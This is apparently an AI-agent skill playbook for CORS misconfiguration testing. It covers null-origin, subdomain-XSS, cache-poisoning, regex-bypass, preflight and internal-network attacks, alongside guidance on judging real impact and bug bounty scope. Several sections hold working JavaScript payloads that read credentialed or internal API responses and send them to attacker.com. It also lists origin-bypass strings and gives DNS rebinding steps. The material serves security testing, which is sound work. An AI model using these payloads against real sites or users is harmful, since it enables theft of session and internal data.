---
name: cors-cross-origin-misconfiguration
description: >-
  CORS misconfiguration testing playbook. Use when analyzing cross-origin trust, credentialed browser reads, origin reflection, preflight policy bugs, and browser-based access to authenticated APIs.
---

# SKILL: CORS Misconfiguration — Credentialed Origins, Reflection, and Trust Boundary Errors

> **AI LOAD INSTRUCTION**: Use this skill when browsers can access authenticated APIs cross-origin. Focus on reflected origins, credentialed requests, wildcard trust, parser mistakes, and origin allowlist bypasses. For JSONP hijacking deep dives, same-origin policy internals, honeypot de-anonymization, and CORS vs JSONP comparison, load the companion [SCENARIOS.md](./SCENARIOS.md). For a worked example of discovering CORS on hidden API subdomains via JS config extraction, see [references/forexfactory-cors-2026.md](./references/forexfactory-cors-2026.md). For a ready-to-customize PoC HTML file, see [templates/poc_cors_exploit.html](./templates/poc_cors_exploit.html).

### Extended Scenarios

Also load [SCENARIOS.md](./SCENARIOS.md) when you need:
- JSONP hijacking complete attack scenario — watering hole + `<script>` cross-origin data theft
- Honeypot de-anonymization via JSONP — use social platform JSONP endpoints to identify anonymous visitors
- Same-origin policy deep dive — protocol/hostname/port definition, `document.domain` subdomain relaxation and its security risks
- CORS vs JSONP technical comparison — methods, error handling, credential behavior, migration path
- CORS exploitation payloads — reflected origin with `credentials: include`, null origin via sandboxed iframe
- Dual-site attack lab pattern — localhost:8981 (target) + localhost:8982 (attacker) testing setup

## 1. WHEN TO LOAD THIS SKILL

Load when:

- Responses contain `Access-Control-Allow-Origin`, `Access-Control-Allow-Credentials`, or preflight headers
- A browser-based attack path might read authenticated API responses
- JSON endpoints appear protected from CSRF but are readable cross-origin

## 2. HIGH-VALUE MISCONFIGURATION CHECKS

| Theme | What to Check |
|---|---|
| wildcard with credentials | `Access-Control-Allow-Origin: *` plus credential support or equivalent broken behavior |
| reflected origin | server echoes arbitrary `Origin` |
| weak allowlist | suffix, prefix, substring, regex, or mixed-case matching errors |
| `null` origin | acceptance of sandboxed, file, or serialized origins |
| preflight trust | overbroad methods and headers |
| internal API exposure | admin or tenant data readable cross-origin |

## 3. QUICK TRIAGE

1. Send crafted `Origin` headers and inspect reflection.
2. Test with and without credentials.
3. Probe allowlist bypasses using attacker subdomains and parser edge cases.
4. If readable data is sensitive, chain to account or tenant impact.

## 4. RELATED ROUTES

- Session or JSON action abuse: [csrf cross site request forgery](../csrf-cross-site-request-forgery/SKILL.md)
- OAuth token leakage and callback binding: [oauth oidc misconfiguration](../oauth-oidc-misconfiguration/SKILL.md)
- API auth context: [api auth and jwt abuse](../api-auth-and-jwt-abuse/SKILL.md)

---

## 5. NULL ORIGIN EXPLOITATION

### How `Origin: null` is sent

| Context | Origin Header Value |
|---------|-------------------|
| Sandboxed iframe (`<iframe sandbox>`) | `null` |
| `data:` URI scheme | `null` |
| `file:` protocol (local HTML) | `null` |
| Cross-origin redirect chain (some browsers) | `null` |
| Serialized data in `blob:` URL from opaque origin | `null` |

### Exploitation

If the server includes `null` in its origin allowlist or reflects it:

```http
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

```html
<iframe sandbox="allow-scripts allow-forms" srcdoc="
<script>
fetch('https://target.com/api/user/profile', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://attacker.com/log?data=' + btoa(JSON.stringify(d))));
</script>
"></iframe>
```

The sandboxed iframe sends `Origin: null` → server reflects `null` → attacker reads credentialed response.

---

## 6. SUBDOMAIN XSS → CORS BYPASS CHAIN

### Attack flow

```text
1. Target API at api.target.com allows CORS from *.target.com
2. Find XSS on any subdomain: blog.target.com, dev.target.com, etc.
3. Exploit XSS to make credentialed requests to api.target.com
4. CORS allows the request → attacker reads sensitive API responses
```

### PoC (injected via XSS on blog.target.com)

```javascript
fetch('https://api.target.com/v1/user/profile', {
    credentials: 'include'
})
.then(r => r.json())
.then(data => {
    navigator.sendBeacon('https://attacker.com/exfil',
        JSON.stringify(data));
});
```

### Why this works

- `blog.target.com` is **same-site** with `api.target.com` → `SameSite` cookies sent
- CORS allowlist includes `*.target.com` → `Access-Control-Allow-Origin: https://blog.target.com`
- Combined: SameSite bypass + CORS read = full API access from XSS on any subdomain

### Reconnaissance for this chain

```text
□ Enumerate subdomains (amass, subfinder, crt.sh)
□ Test each for XSS (stored, reflected, DOM)
□ Check if API CORS accepts subdomain origins
□ Subdomain takeover candidates also qualify
```

---

## 7. VARY: ORIGIN CACHING ISSUE

### Problem

When the server reflects `Origin` in `Access-Control-Allow-Origin` but does **not** include `Vary: Origin` in the response, intermediary caches (CDN, reverse proxy) may serve the same cached response to different origins:

```text
1. Attacker requests: Origin: https://attacker.com
   Response cached with: Access-Control-Allow-Origin: https://attacker.com

2. Victim requests same URL (no Origin or different Origin)
   Cache serves response with: Access-Control-Allow-Origin: https://attacker.com
   → Victim's browser allows attacker.com to read the response (CORS cache poisoning)
```

### Detection

```bash
# Request 1: with attacker origin
curl -H "Origin: https://evil.com" https://target.com/api/data -I

# Request 2: with legitimate origin
curl -H "Origin: https://target.com" https://target.com/api/data -I

# Compare: if both responses have Access-Control-Allow-Origin: https://evil.com
# → cache poisoned, Vary: Origin is missing
```

### Exploitation

```text
1. Warm the cache: send request with Origin: https://attacker.com
2. Wait for victim to access the same cached URL
3. Cached ACAO header allows attacker.com to read the response
4. Attacker page fetches the URL → reads cached response with credentials
```

### Fix verification

```text
□ Response includes Vary: Origin
□ Cache key includes the Origin header
□ Alternatively: Access-Control-Allow-Origin is not reflected (hardcoded allowlist)
```

---

## 8. REGEX BYPASS PATTERNS

Common flawed regex patterns for origin validation:

| Intended Pattern | Flaw | Bypass Origin |
|-----------------|------|---------------|
| `^https?://.*\.target\.com$` | `.*` matches anything including `-` | `https://attacker-target.com` |
| `^https?://.*target\.com$` | Missing anchor after subdomain | `https://nottarget.com`, `https://attacker.com/.target.com` |
| `target\.com` (substring match) | No anchors | `https://attacker.com?target.com` |
| `^https?://(.*\.)?target\.com$` | Missing port restriction | `https://target.com.attacker.com:443` |
| `^https://[a-z]+\.target\.com$` | Missing end anchor for path | N/A (but misses subdomains with `-` or digits) |
| Backtracking-vulnerable regex | ReDoS | `https://aaaa...aaa.target.com` (CPU exhaustion) |

### Test payloads for origin validation bypass

```text
https://attacker.com/.target.com
https://target.com.attacker.com
https://attackertarget.com
https://target.com%60attacker.com
https://target.com%2F@attacker.com
https://attacker.com#.target.com
https://attacker.com?.target.com
null
```

### Advanced: Unicode normalization bypass

```text
https://target.com → https://ⓣarget.com (Unicode homoglyph)
```

Some origin validators normalize Unicode after comparison, while the browser sends the original — or vice versa.

---

## 9. PREFLIGHT ANALYSIS — ESCALATING SEVERITY

When you confirm reflected origin + credentials, **always check preflight (OPTIONS)** — it often reveals the real severity:

```bash
curl -sI -X OPTIONS \
  -H "Origin: https://evil.com" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: Authorization,Content-Type" \
  "https://target-api.example.com/endpoint" | grep -i access-control
```

### Severity escalation based on preflight response:

| Preflight allows | Impact | CVSS delta |
|---|---|---|
| GET only | Read-only data theft | C:H only |
| POST/PUT/PATCH/DELETE | Write operations cross-origin | C:H + I:H |
| `authorization` header | Attacker can attach Bearer tokens | Full auth bypass if token leaks |
| `x-csrf-token` header | CSRF protection completely bypassed | Integrity impact ++ |
| `max-age: 86400` | Preflight cached 24h, reduces detection window | — |

### Key insight: test ALL status codes
CORS headers are often set in middleware (Laravel CORS, Express cors()) that runs **before** route handlers. Verify that even error responses (401, 422, 500) include the CORS headers — this proves it's a blanket misconfiguration, not a single endpoint issue.

```bash
for path in "/valid" "/invalid" "/auth-required"; do
  curl -sI -H "Origin: https://evil.com" "https://api.target.com$path" | grep -i "access-control"
done
```

### Cookie analysis for cross-origin impact
Check if target's cookies have `SameSite=None` — these are automatically sent on cross-origin requests with `credentials: 'include'`:
```bash
curl -sD- "https://api.target.com/" | grep -i "set-cookie" | grep -i "samesite"
```
If `SameSite=None; Secure` → cookies sent cross-origin → immediate exploitability from any HTTPS page.

### Gate first: reflected origin + `credentials: true` is not a finding without a transportable credential

A blanket route-level CORS filter (Envoy/Istio, `cors()` middleware, a framework CorsFilter) can reflect
**every** origin with `Access-Control-Allow-Credentials: true` across an entire fleet and still deserve
**Low/Informational**, because the browser only auto-attaches a credential held in the cookie jar. Decide
this BEFORE writing the finding:

| Observed auth model | Verdict |
|---|---|
| Response sets a session cookie (`SameSite=None`, or same-site) | exploitable — build the PoC |
| Header token (`Authorization: Bearer`, `X-gRPC-Web`) and that header is **absent** from `Access-Control-Allow-Headers` | **not exploitable** — a cross-origin script cannot send it; the preflight cannot succeed |
| Header token and the header **is** allow-listed | only exploitable if the token is readable cross-origin (sibling-host localStorage, URL param, leaked bundle) |

Two sweeps settle it:

1. Cross-reference the ACAO sweep against a `Set-Cookie` sweep — hosts that reflect the origin **and**
   set a cookie are the only real candidates. Fleet-wide reflection with zero cookie-setting hosts = no impact.
2. Read `Access-Control-Allow-Headers` literally. A list like
   `X-gRPC-Web,Origin,X-Requested-With,Content-Type,Accept` without `authorization` means the API cannot
   be driven cross-origin at all. An endpoint answering `401 rpc error: ... missing auth header` to a
   credentialed cross-origin GET is fail-closed = correct behaviour, not a bypass.

Write it as Low with the honest impact sentence ("any origin is reflected with credentials, and no
credential the browser attaches automatically is exposed to a cross-origin caller"), or hold it as a
supporting observation. Never claim session or account compromise you have not demonstrated.

### Determine the transport from the client, then read the cookie's own attributes

Do not infer the auth model from an API probe alone — hook the SPA's `fetch`/`XMLHttpRequest` before
the first script runs and read what it actually sends (recipe:
[spa api client mining](../spa-api-client-mining/SKILL.md), "Reading the wire"). `credentials:"include"`
with **no** auth header means a cookie session; an `Authorization`/custom header built from
localStorage means CORS is inert regardless of how freely the origin is reflected.

Once it is cookie-based, `SameSite` is the whole finding. Two traps that turn an apparent High into
nothing:

- **A same-origin proxy hides the requirement.** If the app reaches its API through a same-origin
  prefix (`/x-api/…`) the session cookie never needed `SameSite=None`, so `Lax` is the likely value
  and a cross-site `fetch` carries no credential. Reflection there is a misconfiguration with zero
  impact — report it that way, not as account takeover.
- **`SameSite=Lax` still rides same-site requests.** Any sibling subdomain origin (XSS, dangling
  CNAME takeover, an abandoned staging host) revives the chain; `evil.com` does not. Check the
  program's scope before building that variant — the XSS is usually the payable bug, not the CORS.
- **A regional host may be the only one exposing the session API.** Sweep the session-auth family
  (`/user/public/site/login`, `/user/private/quick_token`, `/user/private/member/info`) across every
  in-scope API host: one ccTLD host can answer with real business error codes while the main API host
  404s the same path.

Without a logged-in session you cannot read `Domain`/`SameSite`. Say exactly that: one unverified gate,
instead of a severity you cannot defend. If a session owner is available, have them log in themselves and
read **attributes only** — never the cookie values, and never type their credentials for them.

### Anonymous transport test: grep the public bundle, don't ask for an account

When no account exists, settle the transport statically from the client the victim would use. Download the
app shell plus every `<script src>` bundle and count the markers:

```python
pats = {"withCredentials": r"withCredentials\s*:\s*(true|false)",
        "fetch-include":   r"credentials\s*:\s*['\"]include['\"]",
        "cookie-read":     r"document\.cookie",
        "storage-token":   r"localStorage\.(?:getItem|setItem)\(['\"]([^'\"]{2,30})"}
```

Interpretation:

- `withCredentials: false` (or absent) **and** no `credentials:'include'` → the first-party client never
  asks the browser for cookies, so a reflected origin gains nothing against it.
- `document.cookie` / `localStorage` token names present and no `include` → header-token auth; CORS inert.
- Zero hits on a multi-MB bundle is normal for Next.js/Nuxt SSR shells — auth happens server-side. Absence
  proves nothing on its own: pair it with a `Set-Cookie` sweep across GET **and** POST (login/refresh paths
  included) before concluding. Fleet-wide reflection + zero `Set-Cookie` + no credentialed client call =
  informational, not a finding.


---

## 10. BUG BOUNTY SCOPE CHECK — CORS

**CRITICAL:** Many bug bounty programs explicitly exclude "CORS configuration" or "CORS misconfiguration" from scope. **Always check the out-of-scope list BEFORE spending time on CORS testing.** Programs that list it as excluded will reject even a valid reflected-origin + credentials finding.

However, CORS is NOT universally excluded. Many programs accept it when chained to real impact (data theft of PII, session tokens, financial data). The key is proving the **sensitive data** readable via the misconfiguration.

### Where to find CORS vulns that programs DO accept:
- **API subdomains** (not the main www site) — developers often set permissive CORS for "internal" APIs
- **Authenticated endpoints** that return user-specific data (profiles, balances, tokens)
- When you can demonstrate **data exfiltration** from a logged-in victim's session

### Real-world discovery pattern (from ForexFactory 2026 session):
1. Extract `window.FF` / global config from the main page HTML → lists all API endpoints
2. Test CORS headers on each API subdomain independently (mds-api, bds-api, explorer-api, etc.)
3. Main www site had strict CORS / no reflection. But API subdomains reflected ANY origin with credentials:true
4. Impact path: authenticated user visits attacker page → attacker reads their API bearer token / trade data

---

## 11. INTERNAL NETWORK CORS EXPLOITATION

### Scenario

An internal-only API (e.g., `http://192.168.1.100:8080/admin`) is configured with:
```http
Access-Control-Allow-Origin: *
```

Internal APIs often use wildcard CORS because "only internal users can reach it."

### Attack chain

```text
1. Attacker sends victim (internal employee) a link to attacker.com
2. Attacker page JavaScript fetches internal API:
   fetch('http://192.168.1.100:8080/admin/users')
3. CORS allows * → response readable
4. Exfiltrate internal data to attacker server
```

```javascript
// On attacker.com — target internal API from victim's browser
const internalAPIs = [
    'http://192.168.1.1/admin/config',
    'http://10.0.0.1:8080/api/users',
    'http://172.16.0.1:9200/_cat/indices',  // Elasticsearch
    'http://localhost:8500/v1/agent/members', // Consul
];

internalAPIs.forEach(url => {
    fetch(url)
        .then(r => r.text())
        .then(data => {
            navigator.sendBeacon('https://attacker.com/exfil',
                JSON.stringify({url, data}));
        })
        .catch(() => {});
});
```

### Port scanning via CORS timing

Even without `Access-Control-Allow-Origin: *`, the attacker can infer internal service availability:
- **Port open**: connection established → CORS error (different timing)
- **Port closed**: connection refused → fast error
- **Host down**: timeout → slow error

### Combined with DNS rebinding

```text
1. Attacker controls attacker.com with short TTL (e.g., 0 or 1)
2. First DNS resolution: attacker.com → attacker's IP (serves malicious JS)
3. Second DNS resolution: attacker.com → 192.168.1.100 (internal IP)
4. JavaScript on the page fetches attacker.com/admin → now hits internal server
5. Same-origin policy satisfied (same domain) → response readable
```